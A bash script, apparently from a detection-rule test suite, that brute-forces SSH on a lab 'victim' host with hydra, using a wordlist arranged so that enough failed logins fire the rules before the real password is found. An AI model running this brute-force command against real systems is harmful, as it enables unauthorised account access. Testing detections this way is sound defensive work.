#!/usr/bin/env bash
# Brute forces sshd on the victim with hydra (T24). The wordlist ends with the
# real password so hydra finds it after enough failures to fire the rules.
set -euo pipefail

# shellcheck source=lib.sh
source "$(dirname "${BASH_SOURCE[0]}")/lib.sh"
build_attacker

# hydra exits non-zero when it finds a valid password, so the status is checked
# by the output instead of the exit code.
run_attacker hydra -l "$VICTIM_USER" -P /repo/scripts/attacks/passwords.txt \
  -t "${HYDRA_TASKS:-4}" -W "${HYDRA_WAIT_BETWEEN:-0}" -V -f "ssh://$VICTIM_IP" || true
